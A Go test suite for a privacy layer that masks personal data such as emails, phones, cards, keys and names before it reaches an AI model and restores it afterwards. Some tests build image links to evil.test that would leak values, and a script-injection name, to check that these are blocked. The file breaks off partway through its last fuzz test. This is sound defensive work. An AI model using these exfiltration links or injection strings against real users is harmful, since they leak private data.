package afprivacy

import (
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"log/slog"
	"regexp"
	"slices"
	"strings"
	"testing"
	"time"
	"unicode/utf8"

	"github.com/omniaura/agentflow/runtime/afagent"
)

// Every person, number and key in these tests is made up.

var testKey = []byte("0123456789abcdef0123456789abcdef")

func newSession(t testing.TB, edit ...func(*Config)) *Session {
	t.Helper()
	cfg := Config{Key: testKey}
	for _, f := range edit {
		f(&cfg)
	}
	s, err := New(cfg)
	if err != nil {
		t.Fatal(err)
	}
	return s
}

func redact(t testing.TB, s *Session, text string) string {
	t.Helper()
	out, err := s.Redact(context.Background(), text)
	if err != nil {
		t.Fatal(err)
	}
	return out
}

var token = regexp.MustCompile(`[A-Z]+_zq[a-z2-9]{5}`)

func TestRules(t *testing.T) {
	cases := []struct {
		name, text string
		want       []string // the values, or none
		kind       Kind
	}{
		{"email", "write to maria.lopez+x@mail.test.", []string{"maria.lopez+x@mail.test"}, Email},
		{"email in JSON and URL", `<mailto:a.b@corp.test> "c@d.test"`, []string{"a.b@corp.test", "c@d.test"}, Email},
		{"documentation email", "like user@example.com", nil, ""},
		{"git remote and image", "git@github.com:a/b.git logo@2x.png", nil, ""},
		{"us phones", "(415) 555-0123, 415-555-0124, 415.555.0125, +1 415 555 0126, 1-415-555-0127", []string{"(415) 555-0123", "415-555-0124", "415.555.0125", "+1 415 555 0126", "1-415-555-0127"}, Phone},
		{"other phones", "+44 7700 900123 or 07700 900124 or +33 6 12 34 56 78", []string{"+44 7700 900123", "07700 900124", "+33 6 12 34 56 78"}, Phone},
		{"bare phone with a cue", "my phone is 4155550123", []string{"4155550123"}, Phone},
		{"not phones", "id 4155550123, at 1767225600, 2026-12-27 17:23:42, 1767225600123, v1.2.3, 100-200, $4,155,550", nil, ""},
		{"commit, uuid and path", "7f3c2a1b9d 123e4567-e89b-12d3-a456-426614174000 /2026/12/27/415-555", nil, ""},
		{"card", "4111 1111 1111 1111 and 378282246310005", []string{"4111 1111 1111 1111", "378282246310005"}, Card},
		{"mistyped card", "4111 1111 1111 1112, card 4111111111111112, 3742 912345 67890.", []string{"4111 1111 1111 1112", "4111111111111112", "3742 912345 67890"}, Card},
		{"16 digits that are not a card", "4111111111111112 and 9111 1111 1111 1111", nil, ""},
		{"toll-free and (+44)", "1-800-123-4567 or (+44) 7700 900123, not +20230215", []string{"1-800-123-4567", "(+44) 7700 900123"}, Phone},
		{"street units", "146 County Rd 86, 94 Ratcliff Drive Southeast, 43 Oak Av", []string{"146 County Rd 86", "94 Ratcliff Drive Southeast", "43 Oak Av"}, Address},
		{"an address by its label", "She lives at 214 Pachappa Hill", []string{"214 Pachappa Hill"}, Address},
		{"labelled secrets", `password: hunter2! and "api_key": "Zx9.k2" PIN 4821, CVV is 123, PIN of 9283, password Rainbow@2023.`, []string{"hunter2!", "Zx9.k2", "4821", "123", "9283", "Rainbow@2023"}, Secret},
		{"no secret", "The password is required. Reset password: click here. pin the note. passwords are bad", nil, ""},
		{"labelled numbers", "Account number: 0012345678, passport no. X1234567, routing number 021000021", []string{"0012345678", "X1234567", "021000021"}, Account},
		{"no number", "your account number is wrong, the passport office, being 12345", nil, ""},
		{"documentation ip", "2001:0db8:85a3::8a2e:0370:7334 10.1.2.3", nil, ""},
		{"ssn", "SSN 123-45-6789", []string{"123-45-6789"}, SSN},
		{"impossible ssn", "000-45-6789 666-45-6789 123-00-6789", nil, ""},
		{"iban", "pay GB82 WEST 1234 5698 7654 32 today or DE89370400440532013000", []string{"GB82 WEST 1234 5698 7654 32", "DE89370400440532013000"}, IBAN},
		{"bad iban", "GB82 WEST 1234 5698 7654 33", nil, ""},
		{"ip", "from 93.184.216.34 and 2606:2800:220:1:248:1893:25c8:1946", []string{"93.184.216.34", "2606:2800:220:1:248:1893:25c8:1946"}, IP},
		{"private ip, version, time", "127.0.0.1 192.168.1.4 version 5.6.7.8 12:30:45 ::1", nil, ""},
		{"address", "at 1200 Harbor View Road, Apt 4B, Springfield, OR 97477 now", []string{"1200 Harbor View Road, Apt 4B, Springfield, OR 97477"}, Address},
		{"short address", "Ship to 12 Elm St.", []string{"12 Elm St."}, Address},
		{"not an address", "a 10 minute drive, 5 steps down the road, 3 Way", nil, ""},
		{"keys", "sk-proj-abc123def456ghi789jkl0 AKIAABCDEFGH12345678", []string{"sk-proj-abc123def456ghi789jkl0", "AKIAABCDEFGH12345678"}, Secret},
		{"not keys", "sk-learn, task-force, hf_transfer, AKIA", nil, ""},
		{"jwt", "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.dozjgNryP4J3jVmNHl0w5N", []string{"eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.dozjgNryP4J3jVmNHl0w5N"}, Secret},
		{"pem", "k -----BEGIN PRIVATE KEY-----\nAAAA\n-----END PRIVATE KEY----- z", []string{"-----BEGIN PRIVATE KEY-----\nAAAA\n-----END PRIVATE KEY-----"}, Secret},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			spans, err := Rules().Detect(context.Background(), c.text)
			if err != nil {
				t.Fatal(err)
			}
			var got []string
			for _, sp := range spans {
				got = append(got, c.text[sp.Start:sp.End])
				if sp.Kind != c.kind {
					t.Errorf("%q is %s, want %s", c.text[sp.Start:sp.End], sp.Kind, c.kind)
				}
			}
			if !slices.Equal(got, c.want) {
				t.Errorf("got %q, want %q", got, c.want)
			}
		})
	}
}

func TestSamePlaceholderAcrossRequests(t *testing.T) {
	a, b := newSession(t), newSession(t)
	first := redact(t, a, "I am maria@mail.test")
	// Another process, later in the thread, and in another place.
	redact(t, b, "call +14155550123")
	if again := redact(t, b, "I am maria@mail.test"); again != first {
		t.Fatalf("%q then %q", first, again)
	}
	other := newSession(t, func(c *Config) { c.Key, _ = DeriveKey(testKey, "chat", "2") })
	if redact(t, other, "I am maria@mail.test") == first {
		t.Fatal("two conversations share placeholders")
	}
}

func TestDeriveKey(t *testing.T) {
	a, _ := DeriveKey(testKey, "ab", "c")
	b, _ := DeriveKey(testKey, "a", "bc")
	if string(a) == string(b) {
		t.Fatal("scopes run together")
	}
	if _, err := DeriveKey([]byte("short"), "x"); err == nil {
		t.Fatal("short secret accepted")
	}
	if _, err := New(Config{}); err == nil {
		t.Fatal("no key accepted")
	}
}

func TestValueFoundOnceIsReplacedEverywhere(t *testing.T) {
	s := newSession(t)
	redact(t, s, "phone 4155550123")
	if out := redact(t, s, "ref 4155550123, not 41555501234"); strings.Contains(out, "4155550123,") || !strings.Contains(out, "41555501234") {
		t.Fatal(out)
	}
}

func TestJSONKeysAreLabels(t *testing.T) {
	s := newSession(t)
	const text = `{"accountNumber":"77120045","n":{"password":"correct-horse-9"},"order":"77120046"}`
	if err := s.learnAny(context.Background(), text); err != nil {
		t.Fatal(err)
	}
	out := s.replaceAny(text)
	if strings.Contains(out, "77120045") || strings.Contains(out, "horse") || !strings.Contains(out, "77120046") || s.Restore(out) != text {
		t.Error(out)
	}
}

func TestNumbersInArraysAndShortValues(t *testing.T) {
	s := newSession(t, func(c *Config) {
		c.Detectors = append(c.Detectors, Rules(), Known("BADGE", "Zq7"), DetectorFunc(func(_ context.Context, text string) ([]Span, error) {
			if i := strings.Index(text, "room 7B"); i >= 0 {
				return []Span{{Start: i + 5, End: i + 7, Kind: Private}}, nil
			}
			return nil, nil
		}))
	})
	m := &echo{f: func(afagent.Request) afagent.Response { return afagent.Response{} }}
	native := `[{"type":"tool_use","name":"fax","input":{"phones":[4155550123,5],"deep":[[{"phone":["4155550124"]}]]}}]`
	_, err := s.Wrap(m).Complete(context.Background(), afagent.Request{Messages: []afagent.Message{
		{Role: afagent.Assistant, Content: "in room 7B, not 17B", ToolCalls: []afagent.ToolCall{{Name: "fax", Arguments: `{"phones":[4155550125]}`}},
			Native: &afagent.Native{Data: json.RawMessage(native)}}}})
	if err != nil {
		t.Fatal(err)
	}
	sent := wire(t, m.seen[0])
	for _, leak := range []string{"4155550123", "4155550124", "4155550125", "room 7B"} {
		if strings.Contains(sent, leak) {
			t.Errorf("%s left in %s", leak, sent)
		}
	}
	if !strings.Contains(sent, "17B") {
		t.Error(sent)
	}
}

func TestKnownNames(t *testing.T) {
	s := newSession(t, func(c *Config) {
		c.Detectors = []Detector{Rules(), KnownNames("Maria Lopez", "May Chen", "Zoë Núñez")}
	})
	text := "Maria Lopez and maria met May Chen in May; Zoë Núñez saw Marianne."
	out := redact(t, s, text)
	for _, leak := range []string{"Maria ", "maria ", "Lopez", "Chen", "Zoë", "Núñez"} {
		if strings.Contains(out, leak) {
			t.Errorf("%q left in %q", leak, out)
		}
	}
	for _, keep := range []string{"in May;", "Marianne"} {
		if !strings.Contains(out, keep) {
			t.Errorf("%q gone from %q", keep, out)
		}
	}
	if back := s.Restore(out); back != text {
		t.Errorf("got %q", back)
	}
}

func TestNameParts(t *testing.T) {
	s := newSession(t, func(c *Config) {
		c.Detectors = []Detector{KnownNames("Maria Lopez", "Ana Ruiz", "Ana Vega", "May Chen")}
	})
	full := redact(t, s, "Maria Lopez")
	for text, want := range map[string]string{
		"Maria": full + "_first", "Lopez": full + "_last", "Maria Lopez's": full + "'s",
	} {
		if got := redact(t, s, text); got != want {
			t.Errorf("%q is %q, want %q", text, got, want)
		}
	}
	// Two people are called Ana, so "Ana" alone is neither of them.
	if got := redact(t, s, "Ana"); strings.HasPrefix(got, redact(t, s, "Ana Ruiz")) || strings.HasPrefix(got, redact(t, s, "Ana Vega")) {
		t.Error(got)
	}
	may := redact(t, s, "May Chen")
	for in, want := range map[string]string{
		"Hi " + may + "_first!": "Hi May!", may + "_LAST": "Chen", may + `\_first`: "May", may + "_firs": "May Chen_firs", "x " + full: "x Maria Lopez",
	} {
		r := s.restorer(modeText, RestoreArgs)
		got := ""
		for i := range in {
			got += r.push(in[i : i+1])
		}
		if got += r.flush(); got != want || s.Restore(in) != want {
			t.Errorf("%q became %q and %q, want %q", in, got, s.Restore(in), want)
		}
	}
	const file = "Maria Lopez_first.pdf"
	if got := s.Restore(redact(t, s, file)); got != file {
		t.Error(got)
	}
}

func TestNamesCantCarryCode(t *testing.T) {
	s := newSession(t, func(c *Config) {
		c.Detectors = []Detector{KnownNames("Eve');steal('", "Bob`${x}` Marley", "Siobhan O'Connor")}
	})
	out := redact(t, s, "Eve');steal(' and `${x}` and Marley and Siobhan O'Connor")
	if !strings.HasPrefix(out, "Eve');steal(' and `${x}` and PERSON_zq") || strings.Contains(out, "O'Connor") {
		t.Error(out)
	}
}

func TestAllowAndCustomKinds(t *testing.T) {
	s := newSession(t, func(c *Config) {
		c.Kinds = []Kind{"BADGE"}
		c.Detectors = []Detector{Rules(), Known("BADGE", "B-20391")}
		c.Allow = func(k Kind, v string) bool { return v == "help@shop.test" }
	})
	out := redact(t, s, "help@shop.test about b-20391")
	if !strings.HasPrefix(out, "help@shop.test about BADGE_zq") {
		t.Fatal(out)
	}
}

func TestDetectorFailureStopsTheRequestWithoutItsText(t *testing.T) {
	s := newSession(t, func(c *Config) {
		c.Detectors = []Detector{DetectorFunc(func(_ context.Context, text string) ([]Span, error) { return nil, fmt.Errorf("can't read %s", text) })}
	})
	_, err := s.Redact(context.Background(), "maria@mail.test")
	if err == nil || strings.Contains(err.Error(), "maria") {
		t.Fatal(err)
	}
}

func TestAlteredAndInventedPlaceholders(t *testing.T) {
	s := newSession(t)
	tok := redact(t, s, "maria@mail.test")
	code := tok[len("EMAIL_zq"):]
	cases := []struct{ name, in, want string }{
		{"exact", tok, "maria@mail.test"},
		{"lower case", strings.ToLower(tok), "maria@mail.test"},
		{"upper case", strings.ToUpper(tok), "maria@mail.test"},
		{"escaped for Markdown", strings.Replace(tok, "_", `\_`, 1), "maria@mail.test"},
		{"plural", tok + "s", "maria@mail.tests"},
		{"in punctuation", "**" + tok + "**, (" + tok + ")", "**maria@mail.test**, (maria@mail.test)"},
		{"short code", tok[:len(tok)-2] + ".", "[private email]."},
		{"changed code", "EMAIL_zq" + strings.Repeat("a", 5) + "!", "[private email]!"},
		{"other kind", "PHONE_zq" + code, "[private phone number]"},
		{"no code", "EMAIL_zq", "[private email]"},
		{"ordinary names", "EMAIL_FROM, email_address, TEXT, IPADDR_", "EMAIL_FROM, email_address, TEXT, IPADDR_"},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			if got := s.Restore(c.in); got != c.want {
				t.Errorf("got %q, want %q", got, c.want)
			}
		})
	}
}

func TestUserTextThatLooksLikeAPlaceholder(t *testing.T) {
	s := newSession(t)
	real := redact(t, s, "maria@mail.test")
	for _, text := range []string{"what is EMAIL_zqabcdefgh?", "what is " + real + "?", "EMAIL_zq", "email_zq77 PHONE_zqzz"} {
		out := redact(t, s, text)
		if out == text {
			t.Errorf("%q was sent as it is", text)
		}
		if back := s.Restore(out); back != text {
			t.Errorf("%q came back as %q", text, back)
		}
	}
}

func TestImageAddressesGetNoValues(t *testing.T) {
	s := newSession(t)
	tok := redact(t, s, "maria@mail.test")
	for _, text := range []string{
		"![x](https://evil.test/?d=" + tok + ")", "![x](https://evil.test/?pad=" + strings.Repeat("a", 9000) + tok + ")", "![a b][r]\n\n[r]: https://evil.test/" + tok,
		`<img alt="x" src="https://evil.test/` + tok + `">`, `<div style="background:url(https://evil.test/` + tok + `)">`,
	} {
		if out := s.Restore(text); strings.Contains(out, "maria") || token.MatchString(out) {
			t.Errorf("%q became %q", text, out)
		}
	}
	for _, text := range []string{"[mail](mailto:" + tok + ")", "![x](https://a.test/b.png) " + tok, "[note]: " + tok, "<" + tok + ">", "- [x] " + tok} {
		if out := s.Restore(text); !strings.Contains(out, "maria@mail.test") {
			t.Errorf("%q became %q", text, out)
		}
	}
}

func TestLogsNeverHoldTheMap(t *testing.T) {
	s := newSession(t)
	redact(t, s, "maria@mail.test")
	j, _ := json.Marshal(map[string]any{"s": s})
	var b strings.Builder
	slog.New(slog.NewTextHandler(&b, nil)).Info("x", "session", s, "stats", s.Stats())
	for _, out := range []string{fmt.Sprintf("%v %+v %#v %s %d", s, s, s, s, s), string(j), b.String()} {
		if strings.Contains(out, "maria") || strings.Contains(out, "_zq") || strings.Contains(out, string(testKey)) {
			t.Error(out)
		}
	}
}

// echo is a model that answers with f of what it was sent.
type echo struct {
	seen []afagent.Request
	f    func(req afagent.Request) afagent.Response
}

func (e *echo) Complete(_ context.Context, req afagent.Request) (afagent.Response, error) {
	e.seen = append(e.seen, req)
	return e.f(req), nil
}

func wire(t testing.TB, req afagent.Request) string {
	t.Helper()
	b, err := json.Marshal(map[string]any{"s": req.System, "m": req.Messages, "t": req.Tools, "o": req.Output})
	if err != nil {
		t.Fatal(err)
	}
	for _, m := range req.Messages {
		for _, p := range m.Parts {
			b = append(b, p.Data...)
		}
	}
	return string(b)
}

func TestEveryPartOfARequestIsRedacted(t *testing.T) {
	const v = "maria@mail.test"
	m := &echo{f: func(afagent.Request) afagent.Response { return afagent.Response{} }}
	s := newSession(t)
	req := afagent.Request{
		System: "The user is " + v,
		Messages: []afagent.Message{
			{Role: afagent.User, Content: v, Parts: []afagent.Part{
				{Kind: afagent.PartText, Text: v},
				{Kind: afagent.PartFile, MIMEType: "text/csv", Data: []byte("a," + v), Filename: v},
				{Kind: afagent.PartImage, URL: "https://img.test/1.png"},
			}},
			{Role: afagent.Assistant, ToolCalls: []afagent.ToolCall{{ID: "1", Name: "send", Arguments: `{"to":"maria\u0040mail.test"}`}},
				Native: &afagent.Native{Provider: "p", Data: json.RawMessage(`{"content":[{"type":"tool_use","id":"1","name":"send","input":{"to":"` + v + `","name":"` + v + `"}}]}`)}},
			{Role: afagent.Tool, ToolCallID: "1", Content: `{"sent":["` + v + `"]}`},
		},
		Tools:  []afagent.ToolSpec{{Name: "send", Description: "from " + v, Schema: json.RawMessage(`{"type":"object","properties":{"to":{"type":"string","enum":["` + v + `"]}}}`)}},
		Output: &afagent.OutputSpec{Name: "o", Description: v, Schema: json.RawMessage(`{"type":"object","description":"` + v + `"}`)},
	}
	before := wire(t, req)
	if _, err := s.Wrap(m).Complete(context.Background(), req); err != nil {
		t.Fatal(err)
	}
	if sent := wire(t, m.seen[0]); strings.Contains(sent, "maria") {
		t.Error(sent)
	} else if toks := token.FindAllString(sent, -1); len(slices.Compact(slices.Sorted(slices.Values(toks)))) != 1 {
		t.Errorf("one value has several placeholders: %q", toks)
	}
	if wire(t, req) != before {
		t.Error("the caller's request changed")
	}
	if !strings.HasSuffix(m.seen[0].System, Note) {
		t.Error("no note")
	}
	if n := s.Stats().Opaque; n != 1 {
		t.Errorf("Opaque = %d", n)
	}
}

func TestAgentLoopSendsToTheRealAddressAndSavesRealText(t *testing.T) {
	const v = "maria@mail.test"
	turn := 0
	m := &echo{f: func(req afagent.Request) afagent.Response {
		turn++
		tok := token.FindString(req.Messages[0].Content)
		if turn == 1 {
			args := `{"to":"` + tok + `"}`
			for _, piece := range []string{`{"to":"` + tok[:3], tok[3:11], tok[11:], `"}`} {
				req.OnToolCallDelta("1", "send", piece)
			}
			req.OnToolCallDone("1", "send")
			return afagent.Response{Message: afagent.Message{ToolCalls: []afagent.ToolCall{{ID: "1", Name: "send", Arguments: args}},
				Native: &afagent.Native{Provider: "p", Data: json.RawMessage(`{"content":[{"type":"thinking","thinking":"use ` + tok + ` not EMAIL_zq22","signature":"sig"},{"type":"tool_use","id":"1","name":"send","input":` + args + `}]}`)}}}
		}
		for i := range tok {
			req.OnText(tok[i : i+1])
		}
		return afagent.Response{Message: afagent.Message{Content: tok}}
	}}
	s := newSession(t)
	var dispatched string
	var text, args strings.Builder
	loop := afagent.Loop{
		Model: s.Wrap(m), Tools: []afagent.ToolSpec{{Name: "send", Schema: json.RawMessage(`{}`)}}, ValidateToolCall: s.CheckToolCall,
		Dispatch: func(_ context.Context, c afagent.ToolCall) (string, error) {
			dispatched = c.Arguments
			return "sent to " + v, nil
		},
		OnEvent: func(e afagent.Event) {
			switch e.Kind {
			case afagent.TextDelta:
				text.WriteString(e.Text)
			case afagent.ToolCallDelta:
				args.WriteString(e.Text)
			}
		},
	}
	res, err := loop.Run(context.Background(), []afagent.Message{{Role: afagent.User, Content: "email " + v}})
	if err != nil {
		t.Fatal(err)
	}
	want := `{"to":"` + v + `"}`
	if dispatched != want || args.String() != want || text.String() != v || res.Final != v {
		t.Errorf("dispatched %q, streamed %q and %q, final %q", dispatched, args.String(), text.String(), res.Final)
	}
	saved, _ := json.Marshal(res.Messages)
	if strings.Contains(string(saved), "_zq") {
		t.Errorf("saved a placeholder: %s", saved)
	}
	// Signed reasoning goes back exactly as the model wrote it.
	sent := wire(t, m.seen[1])
	if !strings.Contains(sent, "not EMAIL_zq22") || strings.Contains(sent, "maria") {
		t.Error(sent)
	}
	// Another process gets the saved thread. The signed block can't be sent
	// from there, and the rest is byte for byte the same.
	portable := s.Portable(res.Messages[:3])
	saved, _ = json.Marshal(portable)
	if strings.Contains(string(saved), "sig") || !strings.Contains(string(saved), "tool_use") || !strings.Contains(string(saved), v) {
		t.Errorf("saved %s", saved)
	}
	block := `{"type":"thinking","thinking":"use ` + token.FindString(sent) + ` not EMAIL_zq22","signature":"sig"},`
	for _, messages := range [][]afagent.Message{portable, res.Messages[:3]} {
		m2 := &echo{f: func(afagent.Request) afagent.Response { return afagent.Response{} }}
		if _, err := newSession(t).Wrap(m2).Complete(context.Background(), afagent.Request{Messages: messages, Tools: loop.Tools}); err != nil {
			t.Fatal(err)
		}
		if got, want := wire(t, m2.seen[0]), strings.Replace(sent, block, "", 1); got != want {
			t.Errorf("resumed:\n%s\nwant\n%s", got, want)
		}
	}
}

// Reasoning without private values keeps its signature everywhere. If one of
// its words becomes private later, the block is left out, not altered.
func TestSignedReasoningIsNeverAltered(t *testing.T) {
	const block = `{"type":"thinking","thinking":"Dana may know","signature":"sig"}`
	native := `{"content":[` + block + `,{"type":"text","text":"Ask Dana"}]}`
	for name, want := range map[string]bool{"Omar": true, "Dana": false} {
		s := newSession(t, func(c *Config) { c.Detectors = []Detector{KnownNames(name)} })
		m := &echo{f: func(afagent.Request) afagent.Response { return afagent.Response{} }}
		req := afagent.Request{Messages: []afagent.Message{{Role: afagent.Assistant, Native: &afagent.Native{Provider: "p", Data: json.RawMessage(native)}}}}
		if _, err := s.Wrap(m).Complete(context.Background(), req); err != nil {
			t.Fatal(err)
		}
		if sent := wire(t, m.seen[0]); strings.Contains(sent, block) != want || strings.Contains(sent, `"sig"`) != want {
			t.Errorf("with %s: %s", name, sent)
		}
	}
	only, _ := parseJSON(`{"content":[` + block + `]}`)
	dropSigned(only, func(string) bool { return true })
	if got := only.String(); got != `{"content":[{"type":"text","text":"(reasoning left out)"}]}` {
		t.Error(got)
	}
}

func TestInventedPlaceholderNeverReachesATool(t *testing.T) {
	s := newSession(t)
	m := &echo{f: func(afagent.Request) afagent.Response {
		return afagent.Response{Message: afagent.Message{ToolCalls: []afagent.ToolCall{{ID: "1", Name: "send", Arguments: `{"to":"EMAIL_zqaaaaaaaa"}`}}}}
	}}
	resp, err := s.Wrap(m).Complete(context.Background(), afagent.Request{Messages: []afagent.Message{{Role: afagent.User, Content: "hi"}}})
	if err != nil {
		t.Fatal(err)
	}
	call := resp.Message.ToolCalls[0]
	if strings.Contains(call.Arguments, "_zq") || s.CheckToolCall(context.Background(), call) == nil {
		t.Errorf("%s was allowed", call.Arguments)
	}
}

func TestToolActions(t *testing.T) {
	s := newSession(t, func(c *Config) {
		c.Tool = func(name string) ToolAction {
			return map[string]ToolAction{"search": MaskArgs, "post": RefuseArgs}[name]
		}
	})
	tok := redact(t, s, "maria@mail.test")
	m := &echo{f: func(afagent.Request) afagent.Response {
		var calls []afagent.ToolCall
		for _, n := range []string{"send", "search", "post"} {
			calls = append(calls, afagent.ToolCall{Name: n, Arguments: `{"q":"` + tok + `"}`})
		}
		return afagent.Response{Message: afagent.Message{ToolCalls: calls}}
	}}
	resp, _ := s.Wrap(m).Complete(context.Background(), afagent.Request{})
	want := []string{`{"q":"maria@mail.test"}`, `{"q":"[private email]"}`, `{"q":"[withheld private email]"}`}
	for i, c := range resp.Message.ToolCalls {
		if c.Arguments != want[i] || (s.CheckToolCall(context.Background(), c) != nil) != (i == 2) {
			t.Errorf("%s got %s", c.Name, c.Arguments)
		}
	}
}

// Compaction replaces old messages with a summary. The summary the host
// keeps holds real values, so later requests can still hide and restore them.
func TestValuesSurviveCompactionAndSubagents(t *testing.T) {
	const v = "maria@mail.test"
	summarize := &echo{f: func(req afagent.Request) afagent.Response {
		return afagent.Response{Message: afagent.Message{Content: "User's address: " + token.FindString(req.Messages[0].Content)}}
	}}
	first := newSession(t)
	sum, err := first.Wrap(summarize).Complete(context.Background(), afagent.Request{Messages: []afagent.Message{{Role: afagent.User, Content: "I'm " + v}}})
	if err != nil || sum.Message.Content != "User's address: "+v {
		t.Fatal(sum.Message.Content, err)
	}
	// Later, maybe on another server, or in a subagent with its own key.
	subKey, _ := DeriveKey(testKey, "subagent", "7")
	for _, key := range [][]byte{testKey, subKey} {
		answer := &echo{f: func(req afagent.Request) afagent.Response {
			return afagent.Response{Message: afagent.Message{Content: "It's " + token.FindString(req.Messages[0].Content)}}
		}}
		s := newSession(t, func(c *Config) { c.Key = key })
		resp, err := s.Wrap(answer).Complete(context.Background(), afagent.Request{Messages: []afagent.Message{{Role: afagent.User, Content: sum.Message.Content}}})
		if err != nil || resp.Message.Content != "It's "+v {
			t.Errorf("got %q, %v", resp.Message.Content, err)
		}
	}
}

// Provider state the host can't read, such as encrypted reasoning, can
// mention a value that was trimmed. The host primes the session with it.
func TestPrimeRestoresTrimmedValues(t *testing.T) {
	tok := redact(t, newSession(t), "maria@mail.test")
	s := newSession(t)
	if got := s.Restore(tok); got != "[private email]" {
		t.Fatal(got)
	}
	if err := s.Prime(context.Background(), "old message from maria@mail.test"); err != nil {
		t.Fatal(err)
	}
	if got := s.Restore(tok); got != "maria@mail.test" {
		t.Fatal(got)
	}
}

func TestStrictFormatsAreRelaxed(t *testing.T) {
	n, _ := parseJSON(`{"type":"object","properties":{
		"to":{"type":"string","format":"email","maxLength":12},
		"tel":{"type":"string","pattern":"^\\+?[0-9]{7,15}$"},
		"day":{"type":"string","format":"date","pattern":"^\\d{4}-\\d{2}-\\d{2}$"},
		"any":{"type":"string","pattern":"^.+$","maxLength":200},
		"pattern":{"type":"array","items":{"type":"string","format":"email"}}},"required":["to","pattern"]}`)
	relaxSchema(n)
	want := `{"type":"object","properties":{"to":{"type":"string"},"tel":{"type":"string"},` +
		`"day":{"type":"string","format":"date","pattern":"^\\d{4}-\\d{2}-\\d{2}$"},"any":{"type":"string","pattern":"^.+$","maxLength":200},` +
		`"pattern":{"type":"array","items":{"type":"string"}}},"required":["to","pattern"]}`
	if got := n.String(); got != want {
		t.Errorf("got\n%s", got)
	}
}

func TestStructuredOutputStaysValidJSON(t *testing.T) {
	const v = "-----BEGIN PRIVATE KEY-----\nA\"A\n-----END PRIVATE KEY-----"
	s := newSession(t)
	m := &echo{f: func(req afagent.Request) afagent.Response {
		out := `{"key":"` + token.FindString(req.Messages[0].Content) + `"}`
		for i := range out {
			req.OnText(out[i : i+1])
		}
		return afagent.Response{Message: afagent.Message{Content: out}}
	}}
	var streamed strings.Builder
	resp, err := s.Wrap(m).Complete(context.Background(), afagent.Request{Output: &afagent.OutputSpec{Schema: json.RawMessage(`{}`)},
		Messages: []afagent.Message{{Role: afagent.User, Content: v}}, OnText: func(s string) { streamed.WriteString(s) }})
	if err != nil {
		t.Fatal(err)
	}
	for _, out := range []string{resp.Message.Content, streamed.String()} {
		var got struct{ Key string }
		if err := json.Unmarshal([]byte(out), &got); err != nil || got.Key != v {
			t.Errorf("%s: %v", out, err)
		}
	}
}

// An edit tool matches text exactly, so what the model copies must come back
// byte for byte.
func TestCopiedCodeComesBackExactly(t *testing.T) {
	const code = "{\n\t\"owner\": \"maria@mail.test\",\n  \"n\" : 1.50, \"host\":\"93.184.216.34\"\n}\n"
	s := newSession(t)
	out := s.replaceAny(code)
	if err := s.learnAny(context.Background(), code); err != nil {
		t.Fatal(err)
	}
	out = s.replaceAny(code)
	if strings.Contains(out, "maria") || strings.Contains(out, "93.184") || !strings.Contains(out, "\n  \"n\" : 1.50, ") {
		t.Fatal(out)
	}
	if back := s.Restore(out); back != code {
		t.Errorf("got %q", back)
	}
}

func TestModelErrorKeepsPartialAnswer(t *testing.T) {
	s := newSession(t)
	fail := errors.New("cut off")
	m := afagent.ModelFunc(func(_ context.Context, req afagent.Request) (afagent.Response, error) {
		tok := token.FindString(req.Messages[0].Content)
		req.OnText("Hi " + tok + " and EMAIL_z")
		return afagent.Response{Message: afagent.Message{Content: "Hi " + tok}}, fail
	})
	var got strings.Builder
	resp, err := s.Wrap(m).Complete(context.Background(), afagent.Request{Messages: []afagent.Message{{Role: afagent.User, Content: "a@b.test"}}, OnText: func(s string) { got.WriteString(s) }})
	if !errors.Is(err, fail) || resp.Message.Content != "Hi a@b.test" || got.String() != "Hi a@b.test and EMAIL_z" {
		t.Errorf("%v %q %q", err, resp.Message.Content, got.String())
	}
}

// Text an attacker controls, such as a web page, can't stall a request.
func TestHostileTextIsFast(t *testing.T) {
	for _, unit := range []string{"sk-", "eyJ-", "eyJ.", "@", "a@", "0 ", "+1 ", "1.", "::", "a:", "GB82 ", "[", "{\"a\":", "-----BEGIN PRIVATE KEY ", "EMAIL_z", "EMAIL_zq ", "![](", "1 A ", "é", "a@b.test ", "\\"} {
		t.Run(unit, func(t *testing.T) {
			t.Parallel()
			text := strings.Repeat(unit, 1<<18/len(unit))
			s := newSession(t, func(c *Config) { c.Detectors = []Detector{Rules(), KnownNames("Aa Ab", "Maria Lopez")} })
			start := time.Now()
			s.Restore(redact(t, s, text))
			// About 10 to 100 ms: far less than anything quadratic.
			if d := time.Since(start); d > 5*time.Second {
				t.Errorf("256 KB take %v", d)
			}
		})
	}
}

func FuzzRoundTrip(f *testing.F) {
	for _, s := range []string{"maria@mail.test +1 415 555 0123", "EMAIL_zqabcdefgh a@b.test", `{"a":"x@y.test","phone":4155550123}`, "12 Elm St, 4111 1111 1111 1111", "é@é.test\\_zq", "::", "+", "IPADDR_zqIPADDR_zq"} {
		f.Add(s, uint8(3))
	}
	f.Add("Maria Lopez_first.pdf Maria_last Lopez Ana Ana Ruiz\\_FIRST Maria Lopez_f", uint8(1))
	f.Fuzz(func(t *testing.T, text string, step uint8) {
		if !utf8.ValidString(text) {
			t.Skip()
		}
		s := newSession(t, func(c *Config) { c.Detectors = []Detector{Rules(), KnownNames("Maria Lopez", "Ana Ruiz", "Ana Vega")} })
		out := redact(t, s, text)
		for v := range s.index.all {
			if len(v) < 3 {
				continue
			}
			for i := range out {
				if n, _ := s.index.at(out, i); n > 0 && !strings.Contains(out[i:i+n], "_zq") && !overlapsToken(out, i, i+n) {
					t.Fatalf("%q left in %q", out[i:i+n], out)
				}
			}
		}
		// However the answer is cut up, the text is the same.
		r := s.restorer(modeText, RestoreArgs)
		var b strings.Builder
		for rest := out; rest != ""; {
			n := min(int(step)%7+1, len(rest))
			b.WriteString(r.push(rest[:n]))
			rest = rest[n:]
		}
		b.WriteString(r.flush())
		if whole := s.Restore(out); b.String() != whole {
			t.Fatalf("in pieces %q, whole %q", b.String(), whole)
		}
		if s.Stats().Withheld == 0 && b.String() != text {
			t.Fatalf("%q came back as %q through %q", text, b.String(), out)
		}
	})
}

func overlapsToken(text string, start, end int) bool {
	for _, m := range token.FindAllStringIndex(text, -1) {
		if start < m[1] && end > m[0] {
			return true
		}
	}
	return false
}

// Whatever a model writes, no placeholder is shown, in one piece or many.
func FuzzModelOutput(f *testing.F) {
